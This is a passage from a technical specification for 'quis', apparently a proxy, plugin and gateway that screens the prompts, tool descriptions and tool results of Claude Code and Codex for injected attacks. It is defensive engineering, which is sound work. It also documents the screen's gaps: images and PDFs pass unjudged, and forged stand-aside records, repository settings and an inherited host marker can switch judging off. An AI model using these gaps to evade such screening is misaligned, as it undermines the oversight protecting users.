  calibrated match counts and each set's term count: never a term's value or a rule's pattern.
  `--model` and `--endpoint` print the path a request takes (a bare model names no provider and
  is unknown; `--endpoint` is a label of `[a-z0-9._-]`, at most 32 bytes: `anthropic`, `openai`,
  or a label your configuration gives an upstream). `--json` gives the same for a script. Exit 0
  for a circuit quis would start with this configuration (as `quis circuit check` reads it, the
  global options included), 11 otherwise (its problems listed after the account). The file
  stands in for the configuration's own circuit.
- `quis proxy` serves two paths of its own under the token.
  `/<token>/_quis/check/<port>/<provider>/…` is for `quis setup`'s test: judged as the same request
  would be, kept in no conversation and not counted, then sent to that port of this machine instead
  of the upstream, and nowhere else.
  `GET /<token>/_quis/health` answers with the version, the SHA-256 of the program that runs
  (`build`) and a digest of the settings it started with (`settings`).
- `quis setup claude-code` — routes Claude Code through a `quis proxy` user service, in the
  user's own files only. It prints its plan and changes nothing without consent: in a terminal
  it asks; otherwise it stops unless `--yes` is given (`--dry-run` changes nothing; `--status` reports state only: never the token, and a gateway only by its origin).
  - It writes a token file (`~/.config/quis/proxy-token`, mode 600) and a user service, mode
    600 (`~/Library/LaunchAgents/app.archangelmichael.quis-proxy.plist` or
    `~/.config/systemd/user/quis-proxy.service`), which runs `quis proxy --port <n>
    --token-file <file> --session-ttl 8h` (default port 8800), and loads it only with consent.
    The daemon keeps one session per Claude Code session (see `quis proxy`).
  - The service manager has one list per user, and the service the same name in every home folder.
    So quis asks first which file the loaded one came from (`launchctl print`: `path`; `systemctl
    --user show`: `FragmentPath`), links resolved. It stops, replaces or removes a service only when
    it is this home folder's own. Otherwise it leaves it alone and says whose it is: setup then
    changes nothing (exit 11), `--undo` takes out only this home's files, and `--status` says
    `written, not loaded`. quis calls the system's own service manager by its full path, never by a
    PATH. (A test build asks only a stand-in, which `QUIS_TEST_SERVICE_MANAGERS` names.)
    On macOS it starts the next one only when the one before is gone, and waits up to 25 s for that.
    A `quis proxy` that is told to stop gives answers that still run 3 s, then ends with its summary.
  - With consent, it merges `env.ANTHROPIC_BASE_URL = http://127.0.0.1:<n>/<token>/anthropic` into Claude Code's user settings (`$CLAUDE_CONFIG_DIR` or `~/.claude`), keeping the other keys, with a backup, and makes the file mode 600, since the URL carries the token. When it loads the service, it writes them only once the proxy answers under its token; with `--no-load` it writes them at once, and Claude Code cannot reach the model until the service runs. It re-reads the settings just before writing and refuses if they changed since the plan.
  - **Upstream:** `--upstream URL`, else the gateway in those settings. When the settings
    already point at quis (a re-run), it is the gateway from before setup: the one in the
    settings backup, else the one the existing service uses; with neither, setup refuses until
    `--upstream` is given. Never setup's own environment, which an injected instruction could
    set: a value found there is shown in the plan and not used. A URL that reaches quis itself
    (any loopback spelling on the proxy's port, or the quis path shape) is never the upstream.
    The service always sets it, `https://api.anthropic.com` for the public API, so no value
    the service manager holds stands in.
  - **CA bundles** (`SSL_CERT_FILE`, `SSL_CERT_DIR`, `NODE_EXTRA_CA_CERTS`) follow the same
    rule: the settings `env`, or `--ca-bundle PATH`; never setup's own environment. Unset ones
    are written empty. `quis proxy` (and the proxy `quis run` starts) trusts, beside its
    built-in roots, the PEM certificates in the `SSL_CERT_FILE` file, in the
    `NODE_EXTRA_CA_CERTS` file, and in the files of the `SSL_CERT_DIR` folder (at most 1,000
    files of at most 1 MiB each; files that are not PEM certificates are skipped).
  - **The network proxy** (`HTTPS_PROXY`, `HTTP_PROXY`, `ALL_PROXY`, `NO_PROXY`) follows the
    same rule: the settings `env` (either spelling), or `--https-proxy URL` / `--no-proxy
    LIST`; never setup's own environment. All four are written, empty when unset (the proxy's
    HTTP client reads an uppercase variable that is set, even empty, first), so none the
    service manager holds stands in. The plan names each without credentials.
  - The plan names the upstream and each CA bundle with its source.
  - It refuses, changing nothing (exit 11), when: managed policy pins `ANTHROPIC_BASE_URL`,
    sets `allowedProviders`, selects a cloud provider, or cannot be read; the user's settings
    or shell select a cloud provider; the settings cannot be read, are a symlink or not a
    regular file, or are not a JSON object with an `env` object (with `--no-settings` they are
    not read); an existing token file is unusable (the `--token-file` rules); the port is
    taken by another program; or `--upstream` or `--ca-bundle` is unusable; or a network proxy
    is not an http(s) URL, reaches quis itself, or (`NO_PROXY`) spans lines.
  - `--undo` unloads and removes the service and the token file it created. It restores the
    settings from the backup byte for byte when only the quis entry changed; otherwise it
    takes that entry out and keeps later edits. A backup never holds a quis URL, and undo
    fails if the settings still point at quis afterwards. It also deletes Claude Code's
    judgment memory (§6; the key stays), and reports any entry it couldn't delete.
  - A running Claude Code session keeps its old routing until it is restarted.
- `quis setup codex` — routes current Codex (the Rust `codex`, 0.148) through a `quis proxy`
  user service of its own, in the user's own files only, in the shape of `quis setup
  claude-code` (the plan; consent, or `--yes`; `--dry-run`, `--status`, `--undo`, `--no-load`,
  `--no-config`).
  - It writes a token file (`~/.config/quis/codex-proxy-token`, mode 600) and a user service,
    mode 600 (`~/Library/LaunchAgents/app.archangelmichael.quis-proxy-codex.plist` or
    `~/.config/systemd/user/quis-proxy-codex.service`), which runs `quis proxy --port <n>
    --token-file <file> --session-ttl 8h` (default port 8801), and loads it only with consent.
    It sits beside `quis setup claude-code`'s, and undoing one leaves the other.
  - The service is this home folder's own or left alone, as for `quis setup claude-code`.
  - **Upstream:** from Codex's `auth_mode` alone (`$CODEX_HOME/auth.json`, default `~/.codex`;
    that one field is deserialized, never the tokens): `chatgpt` →
    `https://chatgpt.com/backend-api/codex`, `apikey` → `https://api.openai.com/v1`. Any other
    sign-in, or none, is refused until `--upstream URL` is given. Never setup's own
    environment: a value found there is shown in the plan, unused. CA bundles and network
    proxies come from `--ca-bundle`, `--https-proxy` and `--no-proxy` only.
  - With consent, once the proxy answers under its token (at once with `--no-load`), and after
    a backup (`config.toml.quis-backup`, mode 600, never holding a quis URL), it sets in
    `$CODEX_HOME/config.toml` a top-level `openai_base_url =
    "http://127.0.0.1:<n>/<token>/openai"` (before any table) and `[features]
    enable_request_compression = false`; and, so that quis can ask the person in Codex (below), `[features]
    default_mode_request_user_input = true` and a top-level `suppress_unstable_features_warning = true`. Each line it writes is marked with a comment and every
    other line is kept; the result must parse to the original plus exactly those settings. The
    file becomes mode 600. It re-reads the file just before writing and refuses if it changed
    since the plan.
  - **`--no-apps`** (off by default) also writes `[features] apps = false` and runs the proxy
    with `--codex-apps-off --codex-config <config.toml>` (§4.5). `--status` warns when the config
    no longer sets `apps = false`, when a profile turns apps on, and when the service predates
    `--codex-config`. Codex can still turn apps on for one run without changing the config
    (`codex --enable apps`, `-c features.apps=true`, `-p <profile>` with a profile file that
    enables them); quis catches only the profile file, and otherwise trusts the setup.
  - It refuses, changing nothing (exit 11), when: the config sets another `model_provider`, or
    an `openai_base_url` that isn't quis (unless `--upstream` names it); it is not valid TOML, is
    a symlink or not a regular file, or has a shape the line edits can't handle (an inline or
    dotted `features`); an existing token file is unusable; the port is taken by another
    program; or `--upstream`, `--ca-bundle` or a network proxy is unusable or reaches quis
    itself.
  - The plan and `--status` name the refused web search and image generation, whether apps are
    on, and warn when `[features] non_prefixed_mcp_tool_names` is on (MCP tools then lose the
    `mcp__` prefix, so `judge_tools: mcp` judges none of their descriptions).
  - `--undo` unloads and removes the service, the token file it created and its log. It
    restores the config from the backup byte for byte (and its mode) when only setup's lines
    changed, and removes a config setup created; otherwise it takes out just setup's lines and
    keeps later edits, keeping a `[features]` header setup created once keys of the user's
    follow it. It checks its result by parsing and refuses (exit 11, nothing changed) when a
    setting would move; it fails if the config still points at quis afterwards. It also deletes
    Codex's judgment memory (§6; the key stays).
  - A running Codex session keeps its old routing until it is restarted.
- `quis setup claude-code-plugin` — installs the Claude Code plugin (its hooks and mod) at user
  scope through Claude Code's own `claude plugin` CLI, apart from routing, so every Claude Code
  that reads the user's settings loads it: the terminal's, the desktop app's Code tab, and
  Agent SDK hosts.
  - **What it installs:** the plugin's files compiled into quis, so the plugin always matches
    the quis that installs it, written to a one-plugin marketplace (`archangel-michael`, in
    `$XDG_DATA_HOME/quis/claude-code-plugin`, default `~/.local/share/quis/claude-code-plugin`)
    at version `<plugin>-local.<12 hex of their SHA-256>`, so a changed plugin updates.
  - **How:** `marketplace add` or `update`, then `install`, `update` or `enable`, each with
    `--scope user` and bounded to 120 s; then `plugin list --json` must show it enabled at user
    scope at that version. `--claude PATH` names the Claude Code to run (default: `claude` on
    `PATH`).
  - **Consent:** as `quis setup claude-code` (asks in a terminal, otherwise needs `--yes`;
    `--dry-run`).
  - **It refuses,** changing nothing, beside another `archangel-michael` marketplace or another
    `quis` plugin: two copies would judge twice.
  - **`--undo`** uninstalls it, removes the marketplace, its folder and Claude Code's cache of
    it, and restores Claude Code's settings file byte for byte (and its mode) when only the
    plugin's keys changed, else says it changed and leaves it. It also deletes Claude Code's
    judgment memory (§6; the key stays), which the hooks setup (`quis setup claude-code`)
    shares, and says so in its plan, dry run included; running sessions keep remembering until
    they restart. A deletion that fails exits non-zero. A `quis` plugin from another
    marketplace is left alone.
  - **`--status`** reports the install and its version, the stand-aside settings (below), the
    settings folder it looks at (a Claude Code with another `CLAUDE_CONFIG_DIR` needs its own
    setup), and which Claude Code loads it: the terminal's version, whether it runs the mod
    (2.1.287 or later), the desktop app's bundled versions (from folder names, never run) and
    Agent SDK hosts.
  - **Combined with routing:** the hooks and the mod stand down in a routed session, so nothing
    is judged twice; the proxy ignores `claude_code.exclude_dirs`.
- `quis memory status` and `quis memory clear` — judgment memory (§6). `status` prints where
  the store is, whether it is on, where the key is (and, when it isn't in the default (login) Keychain,
  why, or that a key file waits to move into it or to be removed), and how many conversations
  and records each integration has (counts only; it opens no record), pi's included; it says it
  covers pi (aam-pi) and names aam-pi's `pi.key` when that is in the directory. `clear` deletes
  every conversation (pi's too), the key (the Keychain item and the key file), `pi.key` and the
  directory, tries every entry and reports any it couldn't delete (exit non-zero then). Both fall
  back to the default settings on an invalid configuration. `quis memory integration-key
  --protocol aam-jm-key/1 --dir <abs>` (hidden, for aam-pi, §6) reads no configuration: it prints
  the store's key as one line, `aam-jm-key/1 <keychain|file> <64 hex>`, and nothing on stdout for
  another protocol or a relative directory (exit 11) or a directory it can't make or that isn't
  private (exit 17).
- `quis hook <Event>` — the Claude Code plugin's hook handler: the hook's JSON on stdin, its
  decision JSON on stdout, within 5 s (under `fail_mode: open`, a prompt whose local verdict is
  still being judged at 5 s is waited for, up to 12 s; while a circuit judges, a local verdict
  not known by the deadline fails closed whatever `fail_mode` says, §7, and an internal failure
  always does; in hybrid mode a local verdict already known by the deadline, when only the hosted call
  is late, is still the answer under `open`, circuit or not). It keeps no state between
  invocations beyond the counts of what it did (§6, written once its answer is out), the session's
  judgment memory (fingerprints only, §6; prompts and tool
  results, opened within 50 ms, or 120 ms while the key is checked for or found in a usable
  keychain, or not at all; the hook asks the gate's judging version only for
  a text the session judged before) and the plugin's content-free stand-aside record (below). Its messages and reasons carry counts, categories and signal names,
  never values.
- `quis sidecar` — the engine of the Claude Code plugin's mod: one session (maps, judgment
  cache, taint) in its memory only, answering a versioned JSON protocol (2), one request and
  one response per message, each with a deadline (an answer past it is an error, never late;
  in hybrid mode a request's hosted calls, retries included, end by its deadline less a tenth
  of it, at most 250 ms, and the mod gives `judge_user`, `judge_document` and
  `obfuscate_tool_result` 8 s plus 1 s per 256 KiB of their text, at most 20 s, which it learns
  from the hello's `hybrid`);
  a request of another version is refused. `quis sidecar` reads JSON lines on stdin; `quis
  sidecar --listen`, which the mod starts, reads a 32-byte key, as 64 hex characters on one
  line, from stdin and serves a Unix socket in a new private directory (700, the socket 600,
  other users refused) where every request and answer is sealed with ChaCha20-Poly1305
  (RFC 8439) under that key: per-direction counter nonces, each answer bound to its request,
  each request opened once, anything that does not open refused with one fixed answer. The key
  is never in an argument, the environment, a file or a log. `POST /alive` signs a hook's nonce
  and the Claude Code session the sidecar was begun for (Ed25519; the public key is in the
  hello). Ops: `judge_user`, `judge_document` (with `prompt: true` for a program's own prompt, `claude -p`: one
  that is withheld whole, or of which nothing is left, the mod doesn't send, and it counts as `blocked`), `judge_tool_description` (per `judge_tools`),
  `judge_tool_descriptions` (a burst: `items`, at most 1,024 `{tool, text}`, each judged as
  `judge_tool_description` would judge it, those `judge_tools` doesn't judge reserved first and
  the judged ones sent as one request's documents, in order, so a hosted gate sees them in its own
  batches; it answers `texts`, in the items' order, with `issued` and `categories`; anything else
  in `items` is `bad_request`; additive, so the contract stays 4 and an older quis answers
  `unknown_op`), `restore_tool_args` (§4.5: only names this session emitted, `restore.tool_calls`,
  `restore.categories`, taint and the same-file rule; only into tools that act on the machine —
  shell, file tools, MCP — and WebFetch's URL; it answers `refused {kind, message, notice}` for a call the mod must not run,
  `kind` one of `placeholder`, `earlier`, `unclear` and `mark`, with the arguments restored all the same
  for an older mod), `obfuscate_tool_result` (binary data untouched), `restore_display`,
  `status`, `ping`, `selftest`, `begin` (a fresh session for a Claude Code session id, numbering above every
  name the model may hold), `reserve` (names only, below) and `end` (drops the map).
  **Numbering contract 4** (the hello's `numbering`; §4.3): every judging answer carries
  `issued` (the highest number per category the session issued, counts only) and `categories`
  (the placeholder categories the engine can emit: the built-ins, `FLAGGED`, and every custom
  term's, configured, synced or in a named set; the hello and `begin`'s answer carry them too);
  `begin` and `reserve` take `taint_why` beside `taint` (`long_conversation`, `placeholder_words`
  or `unreadable_conversation`, for the counts of §6 only, additive);
  `begin` takes `reserve` (the mod's marks, as floors, up to 999,999,999), `names` (placeholder
  names to reserve exactly: at most 4,097, which the mod picks in range, lowest first),
  `taint: true` (start the session tainted for literals), `earlier` (the transcripts' names in categories quis issues, at most
  4,097: a call that would write one is refused) and `unread: true` (some of them could not be read: any
  name quis has no value for is refused, unless a file holds it); `refused`, `earlier` and `unread` are
  additive, so the contract stays 4, and an older mod or quis behaves as before, silently;
  `reserve {names, taint?}` takes the placeholder names of a text
  the sidecar never sees (at most 4,097, never text; past 4,096 the session taints) and answers
  `{}`. Every answer carries `literals_tainted: true` while the live session is tainted for
  literals (informational, additive). Anything else in those fields is `bad_request`, and a mod
  refuses a sidecar below contract 4. It turns core dumps off (Linux: not
  dumpable; a macOS release build denies a debugger) and ends with its parent, on `end` or on a
  signal, removing its directory. It never ends for being idle (since 2026-12-23), so a session left
  open overnight is protected in the morning; `--idle-ttl` is accepted and has no effect.
- `quis gateway --config gateway.yaml [--record-shapes DIR]` — AAM for Claude Desktop and Cowork in
  third-party inference mode, run by an organisation (access rules in §6; operator guide in
  `apps/aam/integrations/claude-desktop/README.md`). The global `--config` names the gateway file
  here; its `aam_config` names the judging config (§7), else the usual resolution.
  - **Routes:** `POST /v1/messages` and `/v1/messages/count_tokens` (any query) are judged exactly
    as `quis proxy` judges them, plus every `compaction` block (unsigned ones forward-mapped; signed
    or encrypted ones forwarded unchanged, judged read-only once per session, with a counts-only
    warning when quis would change them). Upstream errors pass through unchanged. `GET /v1/models`
    and `/v1/models/<id>` come from the `models` list, else pass through; `HEAD /api/hello` gets 404;
    `GET /healthz` and `/readyz` are unauthenticated and answer only `ok` or a status; everything
    else gets 403.
  - **Upstreams** (`upstream.kind`): `anthropic`, `bedrock-mantle`, `foundry` or
    `anthropic-compatible`, at `upstream.base_url` (`https://`; plain HTTP only to loopback or with
    `upstream.allow_plaintext`), with the organisation's `upstream.auth.api_key` or `bearer`.
  - **Listening:** `listen.address`, `listen.public_hosts`, the built-in TLS listener
    (`listen.tls.cert`, `listen.tls.key`) or TLS ended in front (`listen.allow_plaintext`).
  - **Auth** (`auth.mode`): `tokens` (`auth.tokens_file`: `<sha256> <principal>` lines, mode 600),
    `oidc` (`issuer`, a required `audience`, `jwks_file` or an `https://` `jwks_url` refreshed every
    `jwks_refresh` (1 h) and on an unknown `kid`, at most 1 MiB; `algorithms` RS256 and ES256;
    `principal_claims` `[oid, sub]`; `clock_skew` 60 s, at most 10 min) or `trusted-proxy`
    (`auth.trusted_proxy.secret`, at least 32 characters; a start-up warning names the operator's
    forged-identity-header check).
  - **Limits** (`limits.*`, defaults in brackets):
    - sessions: `idle_ttl` (8 h), `default_session_ttl` (10 min), `session_memory` (64 MiB),
      `principal_memory` (256 MiB), `memory` (1 GiB), `max_sessions_per_principal` (64),
      `max_sessions` (10,000);
    - judging: `judging_concurrency` (the cores), shared elastically and fairly — a lone
      principal's burst may use every permit, and a returned permit goes first to the oldest
      waiting principal holding fewer than half; `queue_timeout` (10 s; for the in-flight budgets
      from the request head, for a judging permit from when the body has arrived; then 503 with an
      integer `retry-after`); `max_concurrent_per_principal` (32, held until a stream ends) and
      `requests_per_minute_per_principal` (off) answer 429;
    - hybrid mode: `hosted_streams` (4, 1–64), the stream calls to the hosted gate in flight at
      once (§1), since one gateway serves the whole organisation's account; above the gate's
      own per-account stream limit it gains nothing (the gate refuses the extra streams with
      429);
    - bodies: `max_request_bytes` (32 MiB, refused from `Content-Length` before anything is read:
      413); `max_json_values` (2,000,000 — every number, string, object key, object and array,
      counted as the body arrives: 413); more than a million objects and arrays (413) or nesting
      deeper than 100 (400) are refused before parsing; `principal_inflight_memory` (256 MiB) and
      `inflight_memory` (1 GiB) hold each request's 4 × length from before its body is read and its
      parse charge (80 bytes per value, 320 per object or array) from before it is parsed, given
      back once the judged body has gone upstream; a body whose charge could never fit gets 413;
    - connections: `header_timeout` (10 s: a request head, a TLS handshake, an idle keep-alive
      connection); `body_timeout` (60 s: how long a body may stall with no bytes, then 408);
      `upload_timeout` (10 min: how long a whole body may take, then 408); `max_connections`
      (4,096; accepting waits) and `max_connections_per_ip` (1,024, `0` off; more are closed at
      once — raise it behind an ingress).
  - **Signed blocks:** each session remembers up to 64 signed blocks it has judged (a digest and
    counts, within `session_memory`), so a summary re-sent on every request is judged and logged
    once per session; the memo goes with the session.
  - **Policy:** `policy.server_tools` (`refuse`) and `policy.subscription_markers` (empty: the public
    docs name no value yet).
  - **Network:** `upstream.proxy` is the only proxy and `upstream.ca_bundle` the only extra trust
    roots, also for the OIDC key set; `upstream.forward_headers` and `upstream.headers` as in §6.
  - **Failure:** a missing `--config`, a gateway file that cannot be read or parsed as YAML, an
    invalid `listen` section, an unreadable TLS file or an unusable `--record-shapes` folder stops
    the start (exit 11); any other invalid setting starts it blocked (`/readyz` 503, judged requests get
    `config.invalid`, problems listed to authenticated callers by field). On `SIGTERM` or Ctrl-C it
    stops accepting and gives open connections 5 s; streams still running then are cut. Core dumps
    are off.
  - **Gap:** images and PDFs pass untouched.
  - **Container image:** an organisation builds it itself; none is published. `apps/aam/Dockerfile`:
    a static musl quis in distroless
    `static-debian12:nonroot`, both bases and the Dockerfile frontend pinned by digest, entrypoint
    `quis gateway --config /etc/quis/gateway.yaml`. Non-root, no shell, no volume; it writes
    nothing, except into a `--record-shapes` folder when one is given (mount a writable volume
    there). It clears distroless's `SSL_CERT_FILE`: the gateway trusts only its built-in roots and
    `upstream.ca_bundle`, and keeps its start-up warning for an operator who sets the variable on
    purpose. CI builds it on every change and asks it for its version. Run it with `--read-only --cap-drop ALL
    --security-opt no-new-privileges` and the config mounted read-only.
  - **`--record-shapes DIR`** writes each judged request's shape only (documented key names, type
    values from a fixed vocabulary at documented positions, lengths), never text, into a private
    folder (700, files 600, at most 10,000 files a run).
- **An invalid config** (§6): `quis run`, `quis pipe` and a local `quis judge` refuse to start
  (exit 11) and list the problems by field (`quis judge --remote` judges on the hosted gate and
  does not load the local judging config; in hybrid mode a missing key, a reporting policy, or,
  under `fail_mode: closed`, a sync the key may not make is an invalid config too); `quis proxy` starts in a blocked mode that answers every judged
  endpoint with the `config.invalid` reply in the provider's format (so a tool already pointed at
  the daemon gets an answer, not a connection error) and refuses `count_tokens`.
- Endpoints: Anthropic `POST /v1/messages` (streaming and not) and `count_tokens` (same
  transform, so counts match what is sent); OpenAI `POST /v1/chat/completions` and
  `POST /v1/responses`. Routing is an **allowlist**: the judged endpoints above, plus the
  content-free reads `GET /v1/models` and `GET /v1/models/<id>` without a request body, pass; every other request — legacy completions,
  conversation or thread APIs, batches, trailing slashes, non-normalised or percent-encoded paths —
  is refused with 403 rather than forwarded unjudged. A WebSocket upgrade of the OpenAI
  `/responses` route is refused with 426 instead (Codex falls back to HTTPS on it at once). A
  compressed request body on a judged endpoint is refused with 415, its message naming Codex's
  setting. A reply to a streaming request that has no Content-Type is read by its first
  character that isn't whitespace (`{` is JSON, anything else an event stream) and restored
  either way; a 2xx reply that is neither is refused with 502 when the request carried
  placeholders, else passed on as is. `/<token>/_quis/health` (above)
  answers locally; a path outside `/anthropic` and `/openai` gets 404; nothing outside the
  allowlist is forwarded.
- **Claude Code:** `ANTHROPIC_BASE_URL` routing works with API-key auth (Claude Code 2.1.12,
  `apps/aam/README.md`); subscription (OAuth) routing is unverified. Hooks can block a prompt
  but not rewrite it, and never see the reply; they can rewrite tool input and output. So the
  proxy does the work, and `integrations/claude-code/` (the plugin `quis`) adds `/quis:setup`,
  `/quis:status`, a skill on placeholders, and hooks that run `quis hook`.
  - **Installing it.** `quis setup` (above) installs it for each login that is ticked, through
    `quis setup claude-code-plugin`, which installs it at user scope, so
    every Claude Code reading the user's settings loads it, the desktop app's Code tab
    included; the public marketplace at the `quis` repository's root installs the same plugin.
  - **Standing aside.** Decided once, when a session starts, by one function in quis. The
    plugin then passes everything through (every hook returns no decision, the mod does
    nothing), and the session's start says why (`quis is off in this session:
    …`):
    - **Inside a protecting host:** `AAM_PROTECTED_BY=aam-pi:<pid>`, which AAM for pi sets only
      while a model call it judged is in flight; that pid must be the parent of this Claude Code
      (found from `CLAUDE_PID`, which must be one of the hook's ancestors; for the mod's
      sidecar, its own parent), *and* `CLAUDE_CODE_ENTRYPOINT` must be `sdk-ts` or `sdk-py`.
      Anything else that inherits the marker is judged: a program pi runs, a `claude` typed
      into pi's shell. A subagent's own aam-pi (§8.2) sets the marker for its own judged
      calls (in pi's process for a foreground child, in its runner for a background one), so
      the plugin stands aside for those too. The marker is one variable per process, so a
      foreground child's call that ends while the parent's streams clears it early: the
      parent's Claude Code may then be judged twice, never not at all. The gap: a Claude Code
      that pi's Claude connection starts while a judged call streams, for a call no aam-pi
      judged (an extension's side call, MCP sampling), inherits the marker and stands aside
      unjudged.
    - **An excluded folder:** `claude_code.exclude_dirs` (§7).
    - **Paused:** `~/.config/quis/paused` is a plain file when the session starts. Running
      sessions stay protected; `clear` doesn't re-read the pause and `compact` keeps what the
      start recorded; `resume` and `fork` decide again.

    Any error in the check protects, and the session's start says so. **The mod** asks its
    session's first sidecar (`QUIS_SIDECAR_SESSION_START=1`), which answers `{"aside":
    reason}` and exits; the mod keeps the answer in memory and in `$.state` (`quis.start`).
    **The hooks:** `SessionStart` writes, for a folder or pause decision, a mode-600 record
    named by a SHA-256 of the session id, holding Claude Code's `<pid>:<start time>` and the
    reason, never anything of the session's text (in
    `~/Library/Caches/app.archangelmichael/claude-code-aside/` on macOS,
    `$XDG_CACHE_HOME/quis/claude-code-aside/` elsewhere; records older than 30 days pruned);
    later hooks stand aside only for the host marker or a record written for their own Claude
    Code, and every prompt of such a session says so: the first in full, every later one in one
    line with the reason (`quis: off in this session (turned off in this folder)`, or `(paused)`), once
    the record notes (` told`) that the first was told; a record without that note, an older
    quis's or one that couldn't be written, gets the full notice again. So a stand-aside record
    written by something else still shows on every prompt. For a session that AAM for pi protects,
    a file `host-<pid>-<start>` in the same folder says so to quis's desktop app. It holds the
    process, its start and the reason; no hook reads it, and it goes once that process has ended
    and another such note is made. This is a convenience, not a
    security boundary: anything running as the user can change these inputs, and a repository's `.claude/settings.json` can disable a
    user-scope plugin. The mod's decision stays in its memory, so a forged record switches off
    the hooks, not the mod.
  - **Getting quis.** The plugin finds quis on `$QUIS_BIN`, `PATH`, `/opt/homebrew/bin`,
    `/usr/local/bin`, `~/.local/bin`, `~/.cargo/bin` and `${CLAUDE_PLUGIN_DATA}/bin`; where Claude
    Code does not set `CLAUDE_PLUGIN_DATA` (the mod's spawned sidecar), the launcher derives it
    from the installed plugin's cache path, and only beside Claude Code's `installed_plugins.json`.
    The plugin's `quis-release.json` pins one quis release — version, GitHub repository, and per platform (`aarch64`/`x86_64` × `apple-darwin`/`unknown-linux-musl`) the
    archive and its SHA-256 — written by the release process from the release's own file, never by
    hand. The hooks' hot path never reads it. With `version: null` nothing is downloaded and the
    "not installed" message names quis's page on GitHub and building from source; with a pin, it names `/quis:setup` and
    building from source.
    - **Download.** With a pin and quis missing, `/quis:setup` shows the plan and asks; then
      `hooks/quis-install.sh` runs through Claude Code's permission prompt: HTTPS only, redirects
      included; at most 64 MiB (curl's limit, a kernel file-size limit on curl, and a count
      afterwards); the archive's SHA-256 checked against the pin before anything is read from it;
      only `quis` extracted, refusing links, devices, paths outside the archive's folder and any
      empty, `.` or `..` path component; its `--version` must name the pinned version; installed as
      `${CLAUDE_PLUGIN_DATA}/bin/quis` in one link or rename — never over an existing quis, never
      through a link or a folder (checked again just before the rename), never with sudo — and its
      SHA-256 recorded in `bin/quis.sha256`, never through a link or into a folder. Any failure
      before the rename installs nothing and says why; if only the record cannot be written, quis
      stays installed, `--update` leaves it alone, and the message says so. `/quis:setup` never
      downloads from anywhere else and never builds; the script's test-only `QUIS_INSTALL_BASE_URL`
      (https on loopback only) can change where the archive comes from, never what is accepted: the
      pin decides.
    - **Update and recall.** When a later plugin version pins another release (an update, or a
      recall of a bad one), a `SessionStart` hook (startup, resume and fork only) says so once if
      the quis in use is the one the plugin downloaded, naming `/quis:setup`; `/quis:setup` shows
      the update and asks, and `quis-install.sh --update` replaces that file only while its SHA-256
      still equals the record (checked before the download and again just before the rename),
      otherwise leaving it alone with the reason. A quis installed any other way (its installer, cargo,
      `PATH`) is never touched, nor a download it shadows.
  - **Routed** means `ANTHROPIC_BASE_URL` points at a quis proxy that answers under its token,
    with no cloud-provider switch on (`CLAUDE_CODE_USE_BEDROCK`, `_VERTEX`, `_FOUNDRY`,
    `_ANTHROPIC_AWS`, `_MANTLE`). A quis URL that does not answer is its own state: Claude
    Code then cannot reach the model at all (it fails closed), and `SessionStart` says so,
    with the commands to restart the service or undo setup.
  - **The mod** (`hooks/register.js`; Claude Code 2.1.287 or later, the CLI and the Desktop
    app's Code tab; `userConfig` `mod`, default `on`). Where the session is not routed, it
    drives `quis sidecar --listen`: `prompt.submit` turns the typed prompt into placeholders
    or drops it with the rejection text (a program's prompt, from `claude -p` or the Agent SDK,
    and text others send in are judged as documents; a program's is dropped only when it is too
    large, can't be judged, or has no letter or digit left once the attack is cut);
    `prompt.attachment` and `prompt.context` judge reminders and context as documents;
    `tool.describe` judges MCP descriptions; `tool.call` restores the arguments before the tool
    runs and judges its result before the model reads it, as a page where the tool brings pages
    back (§5). It doesn't run a call quis refuses (§4.5): the model gets the reason, the person one
    line. `ui.render` (`AssistantMessage`, `UserMessage`) restores placeholders on the terminal
    surface only
    (other surfaces, which may draw elsewhere, show placeholders), the transcript keeping
    them. Binary data never leaves the mod where the result says it is that and it is base64
    (§5). Other base64 data goes to the sidecar and is judged, up to about 1 MB a result; more than
    that stays in the mod, unjudged. A text over `max_segment_bytes` is withheld, or
    the prompt dropped, with `aam.segment_too_large`. It covers those channels, not every
    byte: no allowlist, no withheld-unknown rule. Every message to the sidecar is sealed under
    a key made for that sidecar; an answer that does not authenticate blocks the session.
    **Numbering** (contract 4, §4.3). In Claude Code's session state (`$.state`, declared in
    the plugin's contract) it keeps the highest placeholder number per category its sidecar
    *issued* (each judging answer's `issued`; `quis/issued`), the names in categories the
    engine can emit of the texts it passed on outside the transcript (MCP descriptions, context
    blocks, attachments; category and numbers only, `quis/names`), and whether those ever
    overflowed their bound of 4,097 (`quis/names_overflow`, written first). Every sidecar begins
    above the marks, reserves those names and the transcripts' exactly (`begin`'s `names`), and
    after an overflow is tainted for literals (`begin`'s `taint`), so neither a restarted
    sidecar nor a fresh copy of the mod (a reload, a worker respawn, an option change, `/clear`,
    a resume) issues a name the model has seen; every start but the session's first asks Claude
    Code to re-ask cached reminders, context and MCP descriptions. Categories are learnt from
    every judging answer (`issued`, `categories`); names of one not learnt yet wait in the mod's
    memory, never in `$.state`, and every `begin` reserves them too, up to the bound (4,097
    names in all, lowest first; past it the sidecar taints). Text that reaches the model
    unjudged has its names reserved all the same: a tool description the sidecar doesn't judge
    (`judge_tools`), the parts of a tool result left alone as binary data (only their names go
    to the sidecar, never the data; a part with more than 4,097 is withheld), a built-in tool's
    description passed on while the sidecar is down or over the size limit. On any surface but
    the terminal, and for a reply never drawn, only the reply's placeholder-shaped names go to
    the sidecar (`reserve`).
    **A session's start.** Claude Code binds no session at `SessionStart` (2.1.325): the
    transcript can't be read there and a notice shown there is dropped. So the sidecar begins
    there without the transcript (the marks, the kept and waiting names, and the session id
    Claude Code answers from the process), which lets the plugin's own `SessionStart` hook see
    that the mod judges; nothing is read or tainted for there. A startup has no transcript; a
    session that goes on with one (a resume, `/clear`, a fork, or a start whose source isn't
    known) begins again, with every transcript's names, at the first event that has a session,
    before anything is judged, numbered or restored (until then the mod sends the sidecar only
    `begin`, `end`, `ping` and `selftest`). A notice raised at a session's start is shown at that
    event. A deferred begin that fails loses the sidecar, which is started again in the same
    event, within its one restart. `claude -p`, resumed or not, asks for the context before any
    session is bound (2.1.356). An event Claude Code asks for again (`prompt.context`,
    `prompt.attachment`, `tool.describe`) that comes that early is judged in a sidecar session
    begun without the transcript, and the begin with it stays due until an event that has a
    session. Any other event that can't read the transcript taints. One that can never be read
    taints once; the session doesn't start over.
    **Tool descriptions in bursts.** Claude Code asks for every tool's description at once (about
    590 a turn in 2.1.325). The first of a burst waits 5 ms for the rest, inside its own hook;
    the burst shares one catch-up and goes to `judge_tool_descriptions` 64 descriptions and at
    most 1 MiB (as sent, its JSON) a request, two requests at a time, each with its own deadline
    (in hybrid mode with its size allowance). A request refused for its size or as a bad request
